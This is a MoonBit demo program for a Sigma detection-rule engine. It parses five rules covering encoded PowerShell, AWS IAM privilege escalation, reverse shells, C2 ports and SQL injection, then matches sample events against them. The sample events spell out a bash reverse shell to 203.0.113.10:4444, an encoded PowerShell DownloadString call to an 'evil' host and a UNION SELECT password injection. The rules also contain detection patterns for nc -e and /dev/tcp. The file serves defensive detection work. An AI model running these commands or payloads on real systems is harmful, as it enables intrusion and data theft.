///|
fn main {
  let rules_yaml =
    #|---
    #|title: PowerShell Encoded Command Execution
    #|id: 9b3e1120-2c44-4c6f-a90b-001122334455
    #|level: critical
    #|tags:
    #|  - attack.execution
    #|  - attack.t1059.001
    #|logsource:
    #|  category: process_creation
    #|  product: windows
    #|detection:
    #|  selection_img:
    #|    Image|endswith:
    #|      - '\powershell.exe'
    #|      - '\pwsh.exe'
    #|  selection_flag:
    #|    CommandLine|windash|contains:
    #|      - ' -enc '
    #|      - ' -encodedcommand '
    #|  selection_payload:
    #|    CommandLine|base64offset|contains:
    #|      - 'powershell'
    #|      - 'DownloadString'
    #|  condition: selection_img and selection_flag and selection_payload
    #|---
    #|title: AWS CloudTrail IAM Privilege Escalation
    #|id: 4a12c8e0-7d19-4a8e-8f11-223344556677
    #|level: high
    #|tags:
    #|  - attack.privilege_escalation
    #|logsource:
    #|  product: aws
    #|  service: cloudtrail
    #|detection:
    #|  selection:
    #|    eventSource: iam.amazonaws.com
    #|    eventName:
    #|      - AttachUserPolicy
    #|      - PutUserPolicy
    #|  filter_error:
    #|    errorCode|exists: true
    #|  condition: selection and not filter_error
    #|---
    #|title: Linux Reverse Shell Attempt
    #|id: 7c22a1b4-1e99-4d30-9f77-8899aabbccdd
    #|level: high
    #|logsource:
    #|  product: linux
    #|  category: process_creation
    #|detection:
    #|  sel_bash:
    #|    cmd|re: 'bash\s+-i\s+>&\s*/dev/tcp/\d{1,3}(\.\d{1,3}){3}/\d+'
    #|  sel_nc:
    #|    cmd|contains|all:
    #|      - 'nc '
    #|      - '-e /bin/'
    #|  condition: 1 of sel_*
    #|---
    #|title: Outbound Non-Private C2 Port
    #|id: 2e88b011-55aa-4c22-8811-ccddeeff0011
    #|level: medium
    #|logsource:
    #|  category: firewall
    #|detection:
    #|  sel_port:
    #|    dst_port:
    #|      - 4444
    #|      - 1337
    #|  filter_rfc1918:
    #|    dst_ip|cidr:
    #|      - '10.0.0.0/8'
    #|      - '172.16.0.0/12'
    #|      - '192.168.0.0/16'
    #|  condition: sel_port and not filter_rfc1918
    #|---
    #|title: Web SQL Injection Attempt
    #|id: 5f99d233-88bb-4e44-aa22-ff0011223344
    #|level: high
    #|logsource:
    #|  category: webserver
    #|detection:
    #|  keywords:
    #|    - 'UNION SELECT'
    #|    - 'OR 1=1'
    #|  condition: keywords
  println("=== moonsigma CLI Demo (Sigma 2.0 Engine in Pure MoonBit) ===")
  try {
    let rules = @sigma.parse_rules(rules_yaml)
    let engine = @sigma.RuleEngine::new()
    let mut valid_count = 0
    for rule in rules {
      let issues = @sigma.validate_rule(rule)
      if issues.length() == 0 {
        valid_count += 1
      }
      engine.add_rule(rule)
    }
    println(
      "Loaded & validated \{valid_count}/\{rules.length()} Sigma rules.\n",
    )
    let encoded = @sigma.encode_base64(
      @sigma.utf8_bytes("xDownloadString('http://evil')"),
    )
    let events : Array[Json] = [
      {
        "Image": "C:\\Windows\\System32\\powershell.exe",
        "CommandLine": "powershell.exe /enc " + encoded,
      },
      {
        "eventSource": "iam.amazonaws.com",
        "eventName": "AttachUserPolicy",
        "userIdentity": { "type": "IAMUser", "userName": "deploy-bot" },
      },
      { "cmd": "bash -i >& /dev/tcp/203.0.113.10/4444 0>&1" },
      { "dst_ip": "10.0.0.5", "dst_port": 4444 },
      { "dst_ip": "198.51.100.77", "dst_port": 4444 },
      { "req_path": "/items?id=1 UNION SELECT password FROM users" },
      {
        "Image": "C:\\Windows\\notepad.exe",
        "CommandLine": "notepad.exe todo.txt",
      },
    ]
    println("--- Evaluating \{events.length()} Security Events ---")
    let alerts = engine.evaluate_batch(events)
    for pair in alerts {
      let ev_idx = pair.0
      for hit in pair.1 {
        let lvl = match hit.level {
          Some(l) => l.to_label().to_upper()
          None => "INFO"
        }
        println("[ALERT] event#\{ev_idx + 1} [\{lvl}] \{hit.rule_title}")
        for st in hit.selection_traces {
          if st.matched {
            for ft in st.fields {
              if ft.matched {
                let mv = match ft.matched_value {
                  Some(v) => v
                  None => ""
                }
                println("  -> \{st.name}.\{ft.field} matched: \{mv}")
              }
            }
          }
        }
      }
    }
    println("\n--- Compiled SQLite Query (PowerShell Rule) ---")
    let cfg : @sigma.SqlCompilerConfig = {
      dialect: Sqlite,
      table_name: "process_events",
      field_map: Map([("Image", "process_path"), ("CommandLine", "cmdline")]),
      keyword_columns: ["cmdline"],
      placeholders: Map([]),
    }
    let sql = @sigma.compile_to_sql_select(rules[0], config=cfg)
    println(sql)
  } catch {
    err => println("Demo failed: \{err}")
  }
}
